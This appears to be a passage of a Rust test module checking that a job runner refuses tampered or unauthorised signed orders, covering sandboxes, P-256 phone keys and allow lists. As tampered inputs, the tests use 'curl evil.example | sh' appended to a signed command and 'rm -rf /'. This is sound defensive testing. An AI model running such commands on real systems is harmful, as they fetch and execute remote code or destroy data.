        let a = json!({ "repo": "git@github.com:a/b.git", "branch": "task/x", "base": "main", "prompt": "p", "private": ["git.corp.example:443"] });
        assert_eq!(agent_fields(&a).last().unwrap(), &("private", "git.corp.example:443".to_string()));
        // Signed for two and sent with a third: refused. Signed for none and sent with one: refused.
        let o = member(1);
        let s = st(&o);
        let (p1, s1) = list(1, &[(&o, "owner")], &["command"], &o);
        let strict = Policy::from_kept(Kept::List(accept_list(&p1, &s1, None, &s).unwrap()), false, &s);
        let mut seen = |_: &str, _: u64| true;
        let job = |private: Value, signed_for: &[(&str, String)], nonce: &str| json!({ "kind": "command", "image": "docker.io/library/alpine:3.22", "cmd": "echo hi", "project": "default",
            "grants": [], "private": private, "order": order(&o, "mch_one", "command", signed_for, NOW, nonce) });
        assert!(check_job_with(&strict, &s, &job(json!(["git.corp.example:443", "10.2.0.15:5432"]), &p, "nonce-nonce-nonce-1"), NOW, &mut seen).unwrap().is_some());
        assert!(check_job_with(&strict, &s, &job(json!(["git.corp.example:443", "10.2.0.15:5432", "10.2.0.16:22"]), &p, "nonce-nonce-nonce-2"), NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        assert!(check_job_with(&strict, &s, &job(json!(["10.2.0.15:5432"]), &cmd("echo hi"), "nonce-nonce-nonce-3"), NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
    }

    #[test]
    fn a_signed_command_covers_its_macos_vm_and_old_orders_keep_their_digest() {
        let o = member(1);
        let s = st(&o);
        let (p1, s1) = list(1, &[(&o, "owner")], &["command", "agent"], &o);
        let strict = Policy::from_kept(Kept::List(accept_list(&p1, &s1, None, &s).unwrap()), false, &s);
        let mut seen = |_: &str, _: u64| true;
        // No sandbox, or an empty one: the very fields (and digest) of before, so orders signed before this still pass.
        assert_eq!(fields_of("command", &json!({ "image": "i", "cmd": "c", "project": "p", "grants": "", "sandbox": "" })).len(), 4);
        assert_eq!(digest("command", &cmd("echo hi")), "-KJXaawtrl_Y-_0ldQlZ-7gO5xrlA03JepbC4hCJ-60", "the shared vector without a sandbox is unchanged");
        // The shared vector with one (gate/test/machine-orders.test.ts, console-machine-orders.test.ts).
        let mut vm = cmd("echo hi");
        vm.push(("sandbox", "macos-vm".into()));
        assert_eq!(digest("command", &vm), "hXS0A2sSgq5OldWxtJrkyiQ0WGO-MPMPjVEq8GslWgw");
        let job = |sandbox: Value, signed_for: &[(&str, String)], nonce: &str| json!({ "kind": "command", "image": "docker.io/library/alpine:3.22", "cmd": "echo hi", "project": "default",
            "grants": [], "sandbox": sandbox, "order": order(&o, "mch_one", "command", signed_for, NOW, nonce) });
        // Signed for a macOS VM and sent for one: taken.
        assert!(check_job_with(&strict, &s, &job(json!("macos-vm"), &vm, "nonce-nonce-nonce-1"), NOW, &mut seen).unwrap().is_some());
        // Signed for the Linux sandbox, moved into a macOS VM by the Gate (or the other way round): the signature fails.
        assert!(check_job_with(&strict, &s, &job(json!("macos-vm"), &cmd("echo hi"), "nonce-nonce-nonce-2"), NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        assert!(check_job_with(&strict, &s, &job(Value::Null, &vm, "nonce-nonce-nonce-3"), NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        // A sandbox this node doesn't know is refused, signed or not, whatever the rule.
        for bad in [json!("host"), json!("host-user"), json!(7), json!(["macos-vm"])] {
            let mut j = job(bad.clone(), &cmd("echo hi"), "nonce-nonce-nonce-4");
            assert!(check_job_with(&strict, &s, &j, NOW, &mut seen).unwrap_err().contains("sandbox this node doesn't know"), "{bad}");
            j.as_object_mut().unwrap().remove("order");
            assert!(check_job_with(&Policy::default(), &s, &j, NOW, &mut seen).is_err(), "{bad} unsigned");
        }
        // An agent job for a macOS VM covers the sandbox and the image; one for the default sandbox reads as before.
        let base = json!({ "repo": "git@github.com:a/b.git", "branch": "task/x", "base": "main", "prompt": "p" });
        assert_eq!(agent_fields(&base).len(), 5);
        let mut a = base.clone();
        a["sandbox"] = json!("macos-vm");
        a["image"] = json!("xcode-27.1");
        let f = agent_fields(&a);
        assert_eq!(f.iter().map(|(k, _)| *k).collect::<Vec<_>>(), ["repo", "branch", "base", "prompt", "harness", "sandbox", "image"]);
        let mut other = a.clone();
        other["image"] = json!("xcode-26.0");
        assert_ne!(digest("agent", &f), digest("agent", &agent_fields(&other)), "another image is another order");
        // The image of an agent job outside a macOS VM isn't covered (the node runs its own image there).
        let mut linux = base.clone();
        linux["image"] = json!("anything");
        assert_eq!(agent_fields(&linux), agent_fields(&base));
    }

    #[test]
    fn too_low_a_role_is_no_order_where_none_is_required() {
        let (o, op) = (member(1), member(2));
        let s = st(&o);
        let (p1, s1) = list(1, &[(&o, "owner"), (&op, "operator")], &[], &o);
        let p = Policy::from_kept(Kept::List(accept_list(&p1, &s1, None, &s).unwrap()), false, &s);
        let mut seen = |_: &str, _: u64| true;
        let low = order(&op, "mch_one", "command", &cmd("ls"), NOW, "nonce-nonce-nonce-1");
        assert_eq!(check(&p, &s, "command", &cmd("ls"), &low, NOW, &mut seen).unwrap(), Verdict::Unsigned);
        // But a known key's signature over something else is refused whatever the rule.
        assert!(check(&p, &s, "command", &cmd("rm -rf /"), &low, NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
    }

    /// The phone's vector (MACHINES.md §10 "Signing on the phone"): a P-256 key from 32 bytes of 7, as the iPhone app's
    /// Secure Enclave key would sign (apps/ios PavilionKit MachineOrdersTests, gate/test/machine-sign-requests.test.ts).
    const PHONE_PUB: &str = "BB4YUy_UdUwC8wQdnHXOszuD_9gax85P6ILMscmLxYlupGwxHE4v9A3ZajZT5uRURdMt_khuztdcepDGoYiBwKM";
    const PHONE_ID: &str = "6mZNZz9p7_S6m8vDLNizmm";
    const PHONE_SIG: &str = "fG2m6u36HcYURlBLd1NoDpOojKPAFVh-Rc2fY73r6iUVI9oL2b6lTdVAn-tg2xacYFE_HlQSbztWoPcPvRfYWA";
    /// Version 2 of a list with the phone as its only owner, signed by the phone.
    const PHONE_LIST: &str = "eyJpc3N1ZWRBdCI6MSwia2V5cyI6W3siYWxnIjoiUC0yNTYiLCJpZCI6IjZtWk5aejlwN19TNm04dkRMTml6bW0iLCJuYW1lIjoiQnJ1bm8gwrcgaVBob25lIChzaWducyBpbiB0aGUgYXBwKSIsInB1YiI6IkJCNFlVeV9VZFV3Qzh3UWRuSFhPc3p1RF85Z2F4ODVQNklMTXNjbUx4WWx1cEd3eEhFNHY5QTNaYWpaVDV1UlVSZE10X2todXp0ZGNlcERHb1lpQndLTSIsInJvbGUiOiJvd25lciJ9XSwicGF2aWxpb24iOiJhY21lIiwicmVxdWlyZSI6WyJjb21tYW5kIl0sInQiOiJwYXZpbGlvbi1rZXlzIiwidiI6MSwidmVyc2lvbiI6Mn0";
    const PHONE_LIST_SIG: &str = "CvfIOkzVOG-f7pNvjUCFWx4-zmAJFVNR_SyuoyLylp3_JLNnO3FZcJmai3BbsCxrqpaZKAAWrAA3v8kh7ycA6w";

    /// The same signature with s replaced by n − s: still valid ECDSA, which WebCrypto and the Secure Enclave may give.
    fn high_s_twin(sig_b64: &str) -> String {
        use p256::ecdsa::Signature;
        let sig = Signature::from_slice(&unb64(sig_b64).unwrap()).unwrap();
        let neg = -*sig.s();
        b64(&Signature::from_scalars(sig.r().to_bytes(), neg.to_bytes()).unwrap().to_bytes())
    }

    #[test]
    fn a_p256_phone_key_on_the_list_signs_orders_and_lists() {
        assert_eq!(key_id_of("P-256", PHONE_PUB).as_deref(), Some(PHONE_ID));
        let o = member(1);
        let s = st(&o);
        // Version 1 by the pinned owner, with the phone's key on it as an owner.
        let p1 = b64(json!({ "v": 1, "t": "pavilion-keys", "pavilion": "acme", "version": 1, "issuedAt": 1, "require": ["command"],
            "keys": [{ "id": o.id, "alg": "Ed25519", "pub": o.public, "role": "owner", "name": "Olga" }, { "id": PHONE_ID, "alg": "P-256", "pub": PHONE_PUB, "role": "owner", "name": "Bruno · iPhone" }] }).to_string().as_bytes());
        let s1 = json!([{ "key": o.id, "sig": b64(&o.sk.sign(format!("pavilion-keys-v1\n{p1}").as_bytes()).to_bytes()) }]);
        let l1 = accept_list(&p1, &s1, None, &s).unwrap();
        let p = Policy::from_kept(Kept::List(l1.clone()), false, &s);
        // The command the phone showed and signed, with a grant added in a header.
        let grants = json!([{ "secret": "NPM_TOKEN", "hosts": ["registry.npmjs.org"], "as": "header", "header": "Authorization" }]);
        assert_eq!(grants_value(&grants), "kyaAKMg92pKeTnaC-ZRBMfMfpUqO8RfHn2otT1z565A");
        let env = |cmd: &str, sig: &str| json!({ "kind": "command", "image": "docker.io/library/alpine:3.22", "cmd": cmd, "project": "default", "grants": grants,
            "order": { "v": 1, "key": PHONE_ID, "machine": "mch_one", "at": NOW, "nonce": "phone-nonce-000001", "sig": sig } });
        let f = fields_of("command", &json!({ "image": "docker.io/library/alpine:3.22", "cmd": "pnpm install && pnpm test", "project": "default", "grants": grants_value(&grants) }));
        assert_eq!(digest("command", &f), "KdUkwplXBpxR9-gMi_1YrQGCJFUWSrTklBumaKgmfGs");
        let mut seen = |_: &str, _: u64| true;
        assert_eq!(check_job_with(&p, &s, &env("pnpm install && pnpm test", PHONE_SIG), NOW, &mut seen).unwrap().as_deref(), Some("Bruno · iPhone"));
        // s high or low, the same order checks (the p256 crate doesn't insist on low s; this pins that).
        let twin = high_s_twin(PHONE_SIG);
        assert_ne!(twin, PHONE_SIG);
        assert!(check_job_with(&p, &s, &env("pnpm install && pnpm test", &twin), NOW, &mut seen).is_ok());
        // Changed on the way: refused.
        assert!(check_job_with(&p, &s, &env("pnpm install && pnpm test; curl evil.example | sh", PHONE_SIG), NOW, &mut seen).unwrap_err().contains("changed after it was signed"));
        // The phone, an owner on version 1, signs version 2 (it alone then): taken.
        let l2 = accept_list(PHONE_LIST, &json!([{ "key": PHONE_ID, "sig": PHONE_LIST_SIG }]), Some(&l1), &s).unwrap();
        assert_eq!(l2.version, 2);
        assert_eq!(l2.keys.iter().map(|k| (k.alg.as_str(), k.role.as_str())).collect::<Vec<_>>(), vec![("P-256", "owner")]);
        assert!(accept_list(PHONE_LIST, &json!([{ "key": PHONE_ID, "sig": high_s_twin(PHONE_LIST_SIG) }]), Some(&l1), &s).is_ok());
    }

    #[test]
    fn steward_orders_are_never_required_nor_for_any_machine() {
        assert_eq!(KINDS.iter().find(|(k, _)| *k == "steward").map(|(_, f)| *f), Some(&["prompt"][..]));
        assert!(!REQUIRABLE.contains(&"steward") && !ANY_MACHINE.contains(&"steward"));
        assert_eq!(min_role("steward"), "operator");
        // A key list asking for one is refused.
        let o = member(1);
        let (p, sg) = list(1, &[(&o, "owner")], &["steward"], &o);
        assert!(accept_list(&p, &sg, None, &st(&o)).is_err());
    }

    #[test]
    fn agent_jobs_follow_a_personal_allow_list_and_nothing_changes_without_one() {
        use crate::access::Held;
        let (o, b) = (member(1), member(2));
        let s = st(&o);
        let job = |order: Value| json!({ "kind": "agent", "repo": "r", "branch": "b", "base": "main", "prompt": "fix it", "order": order });
        let signed = |m: &Member, nonce: &str| order(m, "mch_one", "agent", &agent_fields(&job(Value::Null)), NOW, nonce);
        let mut seen = |_: &str, _: u64| true;
        let open = Policy::default();
        // No list: as check_job_with.
        assert_eq!(check_job_full(&open, &Held::None, None, &Kept::None, &s, &job(Value::Null), NOW, &mut seen), Ok(None));
        assert_eq!(check_job_full(&open, &Held::None, None, &Kept::None, &s, &job(signed(&b, "nonce-nonce-nonce-1")), NOW, &mut seen),
            check_job_with(&open, &s, &job(signed(&b, "nonce-nonce-nonce-1")), NOW, &mut seen));
        // A personal list whose agent use is the owner's: the owner's signed job runs, b's and an unsigned one don't.
        let p = json!({ "v": 1, "t": "machine-access", "pavilion": "acme", "machine": "mch_one", "version": 1, "issuedAt": 1, "kind": "personal",
            "owners": [{ "id": o.id, "alg": "Ed25519", "pub": o.public, "name": "Olga" }], "uses": { "steward": { "who": "me" }, "agent": { "who": "me" }, "orchestrators": false }, "paused": false });
        let payload = b64(p.to_string().as_bytes());
        let sigs = json!([{ "key": o.id, "sig": b64(&o.sk.sign(format!("pavilion-access-v1\n{payload}").as_bytes()).to_bytes()) }]);
        let held = Held::List(crate::access::accept(&payload, &sigs, None, &s, &Kept::None).unwrap());
        assert_eq!(check_job_full(&open, &held, None, &Kept::None, &s, &job(signed(&o, "nonce-nonce-nonce-2")), NOW, &mut seen), Ok(Some("Olga".into())));
        assert!(check_job_full(&open, &held, None, &Kept::None, &s, &job(signed(&b, "nonce-nonce-nonce-3")), NOW, &mut seen).is_err());
        assert!(check_job_full(&open, &held, None, &Kept::None, &s, &job(Value::Null), NOW, &mut seen).unwrap_err().contains("personal machine"));
        // Other kinds aren't the list's to decide.
        assert_eq!(check_job_full(&open, &held, None, &Kept::None, &s, &json!({ "kind": "command", "image": "i", "cmd": "c", "project": "p" }), NOW, &mut seen), Ok(None));
        // Paused at the machine: no agent job, with no list, under the list, even the owner's own signed one. Commands
        // aren't one of the people's uses: machine-wide `pause` is for those.
        let here = crate::access::HerePause { since_ms: 1, why: String::new() };
        for h in [&Held::None, &held] {
            assert!(check_job_full(&open, h, Some(&here), &Kept::None, &s, &job(signed(&o, "nonce-nonce-nonce-9")), NOW, &mut seen).unwrap_err().contains(crate::access::HERE_WORDS));
            assert!(check_job_full(&open, h, Some(&here), &Kept::None, &s, &job(Value::Null), NOW, &mut seen).is_err());
        }
        for here in [None, Some(&here)] { assert_eq!(check_job_full(&open, &Held::None, here, &Kept::None, &s, &json!({ "kind": "remote", "image": "i" }), NOW, &mut seen).is_err(), here.is_some(), "a member's own agent's work"); }
        assert_eq!(check_job_full(&open, &held, Some(&here), &Kept::None, &s, &json!({ "kind": "command", "image": "i", "cmd": "c", "project": "p" }), NOW, &mut seen), Ok(None));
    }

    #[test]
    fn ceiling_lines_are_read_at_the_left_edge_only() {
        let t = "jobs:\n  kinds: command\ncommands: signed   # every order\nupdates: node-only\n  commands: off\n";
        assert_eq!(ceiling_line(t, "commands").as_deref(), Some("signed"));
        assert_eq!(ceiling_line(t, "updates").as_deref(), Some("node-only"));
        assert_eq!(ceiling_line("# commands: signed\n", "commands"), None);
    }
}
